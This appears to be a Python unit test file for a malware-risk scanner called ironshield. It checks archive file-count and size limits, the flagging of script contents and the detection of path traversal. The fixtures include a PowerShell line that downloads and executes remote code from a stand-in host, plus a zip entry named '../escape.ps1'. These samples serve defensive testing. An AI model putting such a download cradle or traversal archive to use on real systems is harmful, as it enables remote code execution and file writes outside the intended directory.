from __future__ import annotations

import tempfile
import unittest
import zipfile
from pathlib import Path

from ironshield.cache import ScanCache
from ironshield.scanner import ArchiveLimits, MalwareRiskScanner, ScannerConfig


class ArchiveLimitTests(unittest.TestCase):
    def test_archive_file_count_limit_is_reported(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            archive = root / "many.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr("one.txt", "1")
                zf.writestr("two.txt", "2")
            scanner = MalwareRiskScanner(
                ScannerConfig(
                    use_signature_check=False,
                    archive_limits=ArchiveLimits(max_file_count=1),
                ),
                cache=ScanCache(root / "cache.json"),
            )

            finding = scanner.scan_file(archive)

            self.assertIn("archive_file_count_limit", {reason.code for reason in finding.reasons})

    def test_archive_extracted_size_limit_is_reported(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            archive = root / "large.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr("large.txt", "A" * 64)
            scanner = MalwareRiskScanner(
                ScannerConfig(
                    use_signature_check=False,
                    archive_limits=ArchiveLimits(max_extracted_size=8),
                ),
                cache=ScanCache(root / "cache.json"),
            )

            finding = scanner.scan_file(archive)

            self.assertIn("archive_extracted_size_limit", {reason.code for reason in finding.reasons})

    def test_archive_contents_surface_child_reasons(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            archive = root / "scripts.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr("runme.ps1", "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/test')")
            scanner = MalwareRiskScanner(
                ScannerConfig(use_signature_check=False),
                cache=ScanCache(root / "cache.json"),
            )

            finding = scanner.scan_file(archive)

            self.assertIn("archive_contents", {reason.code for reason in finding.reasons})
            self.assertEqual(len(finding.children), 1)
            self.assertIn("script_file", {reason.code for reason in finding.children[0].reasons})

    def test_archive_path_traversal_name_is_reported(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            archive = root / "traversal.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr("../escape.ps1", "Write-Host bad")
            scanner = MalwareRiskScanner(
                ScannerConfig(use_signature_check=False),
                cache=ScanCache(root / "cache.json"),
            )

            finding = scanner.scan_file(archive)

            self.assertIn("archive_path_traversal", {reason.code for reason in finding.reasons})


if __name__ == "__main__":
    unittest.main()
